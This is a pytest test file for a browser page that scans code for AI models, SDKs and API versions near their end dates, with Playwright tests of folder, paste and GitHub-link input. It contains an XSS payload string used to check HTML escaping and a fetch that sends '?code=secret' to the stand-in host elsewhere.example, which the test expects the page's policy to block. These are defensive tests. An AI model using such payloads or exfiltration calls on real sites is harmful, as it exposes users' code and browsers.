"""The page "Check your code": the same answers as the command, from a package that needs nothing else, and no way out for the files."""
import datetime as dt
import functools
import http.server
import io
import json
import re
import subprocess
import sys
import threading
import time
import zipfile
from pathlib import Path

import pytest

from noosbridge import registry, sunsets
from noosbridge.registry import Find, Provider, Sunset

ROOT = Path(__file__).resolve().parent.parent
if not (ROOT / "site/browser.py").exists():
    pytest.skip("the website is not part of the package", allow_module_level=True)
sys.path.insert(0, str(ROOT / "site"))
import browser  # noqa: E402
import build  # noqa: E402
import runtime  # noqa: E402

BAD = "</code><script>alert(1)</script><img src=x onerror=alert(1)>\"'&{n}"


def sunset(id="old-1", kind="model", **find):
    return Sunset(id=id, title="Old thing", kind=kind, date="2027-01-14", quote="Gone on 2027-01-14", source="https://example.com/end", checked=dt.date(2026, 12, 30), find=Find(**find))


def provider(slug, *sunsets):
    return Provider(slug=slug, name=slug.title(), category="ai", homepage="https://example.com", pages=("https://example.com/end",), sunsets=sunsets)


RECORD = [provider("one", sunset(tokens=("old-model-1",), context=("one-sdk",)), sunset("old-lib", "sdk", packages=("pypi:old-lib<3", "npm:old-lib<3")), sunset("old-api", "version", tokens=("2024-01",), context=("one-sdk",))),
          provider("two", sunset(tokens=("old-model-1",), context=("two-sdk",)))]


def check(lang="en"):
    return browser.Check(lang, "2026-12-30", RECORD)


def found(c):
    return {(f.provider.slug, f.sunset.id): [(p.line - 1) // c.gaps + 1 for p in f.places if p.where == "code"] for f in c.search.report({}).findings}


# --- Pasted text

@pytest.mark.parametrize("text, expected", [
    ("old-model-1", {("one", "old-1"): [1], ("two", "old-1"): [1]}),                                         # whose it is, nobody knows
    ("import one_sdk  # one-sdk\nask('old-model-1')\n", {("one", "old-1"): [2]}),                            # here the text says it
    ("other-model\r\n\r\n- old-model-1\r\n", {("one", "old-1"): [3], ("two", "old-1"): [3]}),
    ("\n".join(["old-model-1"] * 30), {("one", "old-1"): list(range(1, 31)), ("two", "old-1"): list(range(1, 31))}),  # a list is no table of names
    ("old-lib==2.1\n", {("one", "old-lib"): [1]}), ("# mine\nold-lib>=1,<3\nother", {("one", "old-lib"): [2]}), ("old-lib==3.0", {}),
    ('{"dependencies": {\n"old-lib": "^2.0"}}', {("one", "old-lib"): [2]}), ('[project]\nname = "x"\ndependencies = [\n"old-lib<3"]', {("one", "old-lib"): [4]}),
    ("const x = ask('old-model-1'); // the usual\n", {("one", "old-1"): [1], ("two", "old-1"): [1]}),
    ("2024-01", {}), ("", {}),                                                                                # only names of models are plain enough to stand alone
])
def test_pasted_text(text, expected):
    c = check()
    c.paste(text)
    assert found(c) == expected


def test_a_file_still_needs_its_context():
    c = check()
    c.read("app.py", b"ask('old-model-1')")
    assert found(c) == {}


def test_a_long_line_costs_no_time():
    start = time.monotonic()
    for text in ("a" * 200_000, "a " * 100_000, "a=" * 100_000, "[a" * 100_000, "'a' : " * 50_000):
        check().paste(text)
        check().paste("\n".join([text[:199]] * 500))
    assert time.monotonic() - start < 20


# --- Which files

def test_the_same_files_as_the_command(tmp_path):
    names = ["app.py", "package.json", "src/deep/ask.ts", "tests/test_app.py", "README.md", "logo.png", "node_modules/x/index.js", "env/pyvenv.cfg", "env/lib/x.py", "src/env/y.py", "yarn.lock",
             "third_party/z.py", "requirements/base.txt", "notes.txt"]
    for name in names:
        (tmp_path / name).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / name).write_text("x = 1\n")
    c = check()
    chosen = [names[i] for i in c.choose(names)]
    assert len(chosen) == sunsets.search([tmp_path], RECORD).files and set(chosen) == {"app.py", "package.json", "src/deep/ask.ts", "tests/test_app.py", "src/env/y.py", "requirements/base.txt"}
    assert chosen[:3] == ["package.json", "requirements/base.txt", "app.py"] and chosen[-1] == "tests/test_app.py"
    assert [names[i] for i in c.choose(names, 2)] == chosen[:2] and c.total == 6
    for name in chosen[:2]:
        c.read(name, b"x = 1\n")
    assert "Read 2 of 6 files" in c.html()


# --- The answer

def test_names_of_files_never_become_code():
    c = check()
    c.read(f"{BAD}/a.py", b"one-sdk old-model-1")
    c.read("#a?b/ü.py", b"one-sdk old-model-1")
    html = c.html("owner/name")
    assert "<script" not in html and "<img" not in html and "&lt;script&gt;" in html
    assert 'href="https://github.com/owner/name/blob/HEAD/%23a%3Fb/%C3%BC.py#L1"' in html
    assert not re.search(r'href="(?!https://|\.\./)', html)


def test_the_answer_leads_to_the_proof():
    for lang, words in (("en", ("1 stop date found in the code. Next: 2027-01-14, in 15 days.", "Used in", "Stops in <b>15</b> days")), ("vi", ("Tìm thấy 1 ngày dừng trong mã nguồn. Gần nhất: 2027-01-14, còn 15 ngày.", "Dùng ở", "Ngừng sau <b>15</b> ngày"))):
        c = check(lang)
        for i in range(8):
            c.read(f"app/{i}.py", b"one-sdk\n\nold-model-1")
        c.read("tests/a.py", b"one-sdk old-model-1")
        html = c.html()
        assert all(w in html for w in words) and f'<a href="{"../../vi" if lang == "vi" else ".."}/one/old-1/"' in html and "<mark>2027-01-14</mark>" in html
        assert html.count("<code>app/") == 8 and html.index("<details>") > html.index("app/5.py:3") and "github.com" not in html


def test_nothing_found_and_only_named():
    c = check()
    assert "No source files to read here." in c.html()
    c.read("a.py", b"x = 1")
    c.read("b.py", b"\0\0\0")
    assert c.missed == 1 and "No known stop date touches this code." in c.html() and "does not prove" in c.html()
    c.read("tests/a.py", b"one-sdk old-model-1")
    assert '<details class="minor" open>' in c.html()


# --- What the browser gets

def test_the_package_needs_nothing_else(tmp_path):
    """Isolated and without site-packages, so nothing but the zip and Python itself can answer."""
    packed = build.engine(registry.load_all())
    assert packed == build.engine(registry.load_all()) and len(packed) < 300_000
    zipfile.ZipFile(io.BytesIO(packed)).extractall(tmp_path)
    code = f"import sys; sys.path.insert(0, {str(tmp_path)!r}); import browser; c = browser.Check('en', '2026-12-30', browser.load()); c.paste('gpt-3.5-turbo'); sys.stdout.write(ascii(c.html()))"
    done = subprocess.run([sys.executable, "-ISc", code], capture_output=True, text=True, timeout=60)
    assert "Line 1" in done.stdout and "../openai/gpt-3.5-turbo/" in done.stdout, done.stderr


def test_python_for_the_browser_is_the_file_it_should_be(tmp_path, monkeypatch):
    monkeypatch.setattr(runtime, "KEPT", tmp_path)
    (tmp_path / runtime.SOURCE.rpartition("/")[2]).write_bytes(b"something else")
    with pytest.raises(SystemExit, match="not the file it should be"):
        runtime.files()


# --- In a real browser: needs Chrome and `pip install playwright`

@pytest.fixture(scope="module")
def address(tmp_path_factory):
    pytest.importorskip("playwright.sync_api")
    out = tmp_path_factory.mktemp("site")
    build.write(build.build(registry.load_all(), dt.date.today()) | runtime.files(), out)

    class Quiet(http.server.SimpleHTTPRequestHandler):
        extensions_map = http.server.SimpleHTTPRequestHandler.extensions_map | {".mjs": "text/javascript", ".js": "text/javascript", ".wasm": "application/wasm"}

        def log_message(self, *args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(Quiet, directory=out))
    threading.Thread(target=server.serve_forever, daemon=True).start()
    yield f"http://127.0.0.1:{server.server_port}/"
    server.shutdown()


@pytest.fixture(scope="module")
def chrome(address):
    from playwright.sync_api import sync_playwright
    with sync_playwright() as p:
        started = p.chromium.launch(channel="chrome")
        yield started
        started.close()


@pytest.fixture
def page(chrome, address):
    context = chrome.new_context()
    page = context.new_page()
    page.wrong = []
    page.on("pageerror", lambda e: page.wrong.append(str(e)))
    page.goto(f"{address}check/")
    yield page
    context.close()
    assert not page.wrong


def answer(page) -> str:
    """The heading of the answer, or what went wrong. The policy of the page forbids Playwright's own way to wait."""
    end = time.monotonic() + 90
    while time.monotonic() < end:
        if page.locator(".answer h2").count() and page.locator(".answer").is_visible():
            return page.locator(".answer h2").first.inner_text()
        if page.locator(".busy[data-problem]").count():
            return page.locator(".busy p").inner_text()
        page.wait_for_timeout(50)
    raise AssertionError(f"no answer: {page.locator('.busy').inner_text()}")


def places(page) -> set:
    return set(page.locator(".answer dd li code").all_text_contents())


def test_a_folder_gives_the_same_as_the_command(page):
    page.set_input_files("[type=file]", ROOT / "examples/app")
    assert "found in the code" in answer(page)
    report = sunsets.search([ROOT / "examples/app"], registry.load_all())
    assert places(page) == {f"{p.file.partition('examples/app/')[2]}:{p.line}" for f in report.findings for p in f.places}
    assert len(report.findings) == page.locator(".answer .stop").count() >= 3


# A window to choose a folder cannot be operated from here, and neither can a real drop, so the page gets the objects that these would bring
MAKE = """async files => {
    const root = await navigator.storage.getDirectory();
    for (const [path, text] of Object.entries(files)) {
        const folders = path.split('/'), name = folders.pop();
        let at = root;
        for (const folder of folders) at = await at.getDirectoryHandle(folder, { create: true });
        const out = await (await at.getFileHandle(name, { create: true })).createWritable();
        await out.write(text);
        await out.close();
    }
    window.showDirectoryPicker = async () => root;
}"""
DROP = """files => {
    const file = (name, text) => ({ isFile: true, isDirectory: false, name, file: done => done(new File([text], name)) });
    const folder = (name, inside) => ({ isFile: false, isDirectory: true, name, createReader: () => {
        const parts = [inside.slice(0, 1), inside.slice(1), []];  // a browser gives them in portions, an empty one is the end
        return { readEntries: done => done(parts.shift()) };
    } });
    const tree = under => {
        const names = [...new Set(Object.keys(files).filter(path => path.startsWith(under)).map(path => path.slice(under.length).split('/')[0]))];
        return names.map(name => files[under + name] === undefined ? folder(name, tree(`${under}${name}/`)) : file(name, files[under + name]));
    };
    const drop = new Event('drop', { cancelable: true });
    drop.dataTransfer = { items: [{ webkitGetAsEntry: () => folder('shop', tree('')) }] };
    dispatchEvent(drop);
}"""


@pytest.mark.parametrize("way", ["choose", "drop"])
def test_a_folder_without_what_nobody_wrote(page, way):
    used = "from openai import OpenAI\nask(model='gpt-3.5-turbo')"
    files = {"a.py": used, "src/deep/b.py": used, "node_modules/x/c.py": used, "src/node_modules/x/d.py": used, "tests/e.py": used, "big.py": "x" * 2_000_001}
    page.evaluate(MAKE if way == "choose" else DROP, files)
    if way == "choose":
        page.click(".folder button")
    assert "1 stop date found" in answer(page) and places(page) == {"a.py:2", "src/deep/b.py:2", "tests/e.py:2"}
    assert "Read 3 files" in page.locator(".answer .read").inner_text() and "Read 3 of" not in page.locator(".answer").inner_text()


def test_a_text_twice(page):
    for text in ("gpt-3.5-turbo", "from openai import OpenAI\nask(model='gpt-3.5-turbo')"):
        page.fill("#text", text)
        page.click(".text button")
        assert "1 stop date found" in answer(page) and places(page) == {"gpt-3.5-turbo"}


def test_a_repository_from_a_link(page, address):
    files = {f.relative_to(ROOT / "examples/app").as_posix(): f.read_bytes() for f in (ROOT / "examples/app").rglob("*") if f.is_file()}
    asked = []

    def github(route):
        url = route.request.url
        asked.append(url)
        if url.startswith("https://api.github.com/repos/acme/shop/"):
            tree = [{"path": name, "type": "blob", "mode": "100644", "size": len(raw)} for name, raw in files.items()]
            tree += [{"path": "node_modules/x.js", "type": "blob", "mode": "100644", "size": 5}, {"path": "big.py", "type": "blob", "mode": "100644", "size": 3_000_000}, {"path": "link.py", "type": "blob", "mode": "120000", "size": 5}]
            route.fulfill(json={"tree": tree}, headers={"access-control-allow-origin": "*"})
        elif url.startswith("https://raw.githubusercontent.com/acme/shop/HEAD/"):
            route.fulfill(body=files[url.partition("/HEAD/")[2]], headers={"access-control-allow-origin": "*"})
        else:
            route.fulfill(status=403 if "busy" in url else 404, json={}, headers={"access-control-allow-origin": "*", "access-control-expose-headers": "x-ratelimit-reset", "x-ratelimit-reset": "1800000000"})

    page.context.route(re.compile(r"https://(api\.github|raw\.githubusercontent)\.com/"), github)
    page.goto(f"{address}check/?repo=https%3A%2F%2Fgithub.com%2Facme%2Fshop%2Ftree%2Fmain")
    assert "found in the code" in answer(page)
    assert page.url.endswith("/check/?repo=acme/shop") and page.locator(".share code").inner_text() == page.url
    assert page.locator(".answer dd li a").first.get_attribute("href").startswith("https://github.com/acme/shop/blob/HEAD/")
    assert places(page) == {f"{p.file.partition('examples/app/')[2]}:{p.line}" for f in sunsets.search([ROOT / "examples/app"], registry.load_all()).findings for p in f.places}
    assert not [url for url in asked if "node_modules" in url or "big.py" in url or "link.py" in url]
    for name, words in (("acme/missing", "no public repository called acme/missing"), ("acme/busy", "It answers again at"), ("acme", "owner/name")):
        page.fill("#repo", name)
        page.click(".repo button")
        assert words in answer(page)


def test_the_browser_keeps_the_files_here(page):
    """The policy also binds a worker that the page starts. The other website would answer, so only the policy can say no."""
    page.context.route("https://elsewhere.example/**", lambda route: route.fulfill(body="got it", headers={"access-control-allow-origin": "*"}))
    try_it = """async () => {
        const ask = "fetch('https://elsewhere.example/?code=secret').then(() => 'sent', () => 'refused')";
        const worker = new Worker(URL.createObjectURL(new Blob([`${ask}.then(postMessage)`])));
        return [await fetch('https://elsewhere.example/?code=secret').then(() => 'sent', () => 'refused'), await new Promise(done => { worker.onmessage = e => done(e.data); })];
    }"""
    assert page.evaluate(try_it) == ["refused", "refused"]


def test_the_home_page_leads_here(page, address):
    page.goto(f"{address}vi/")
    page.fill(".check input", "acme")
    page.click(".check form button")
    assert page.url.startswith(f"{address}vi/check/?repo=acme") and "chủ/tên" in answer(page)
